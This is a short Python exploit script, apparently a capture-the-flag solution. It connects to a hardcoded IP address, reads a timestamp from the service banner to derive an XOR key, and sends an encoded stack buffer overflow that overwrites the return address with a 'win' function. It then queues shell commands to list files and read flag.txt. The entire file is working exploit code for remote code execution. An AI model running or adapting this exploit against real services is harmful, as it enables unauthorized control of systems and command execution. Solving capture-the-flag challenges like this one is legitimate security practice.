import socket
import struct
from datetime import datetime, timezone

HOST = "143.198.163.4"
PORT = 3000

WIN = 0x080491f6
OFFSET = 68
READ_SIZE = 0xA0

def p32(x: int) -> bytes:
    return struct.pack("<I", x)

def encode_payload(data: bytes, start_key: int) -> bytes:
    buf = bytearray(data)
    key = start_key & 0xffffffff

    for off in range(0, len(buf), 4):
        kb = p32(key)
        n = min(4, len(buf) - off)
        for i in range(n):
            buf[off + i] ^= kb[i]
        key = (key + 1) & 0xffffffff

    return bytes(buf)

def recv_until(sock: socket.socket, marker: bytes) -> bytes:
    data = b""
    while marker not in data:
        chunk = sock.recv(4096)
        if not chunk:
            break
        data += chunk
    return data

def parse_epoch_from_banner(text: str) -> int:
    for line in text.splitlines():
        if "Currently the time is:" in line:
            timestr = line.split("Currently the time is: ", 1)[1].strip()
            dt = datetime.strptime(timestr, "%a %b %d %H:%M:%S %Y").replace(tzinfo=timezone.utc)
            return int(dt.timestamp())
    raise ValueError("Could not find time line in banner")

def main():
    with socket.create_connection((HOST, PORT), timeout=5) as s:
        banner = recv_until(s, b"2026\n")
        text = banner.decode(errors="ignore")
        print(text, end="")

        start_key = parse_epoch_from_banner(text)

        plain = b"A" * OFFSET + p32(WIN)
        plain = plain.ljust(READ_SIZE, b"B")
        encoded = encode_payload(plain, start_key)

        # Keep commands simple and absolute where possible.
        # They must be queued in the same send so /bin/sh can consume them
        # immediately after the vulnerable read returns into win().
        cmds = (
            b"/bin/pwd\n"
            b"/bin/ls\n"
            b"/bin/cat flag.txt\n"
            b"/bin/cat ./flag.txt\n"
            b"exit\n"
        )

        payload = encoded + cmds

        s.sendall(payload)
        s.shutdown(socket.SHUT_WR)

        out = b""
        while True:
            chunk = s.recv(4096)
            if not chunk:
                break
            out += chunk

        print(out.decode(errors="ignore"))

if __name__ == "__main__":
    main()
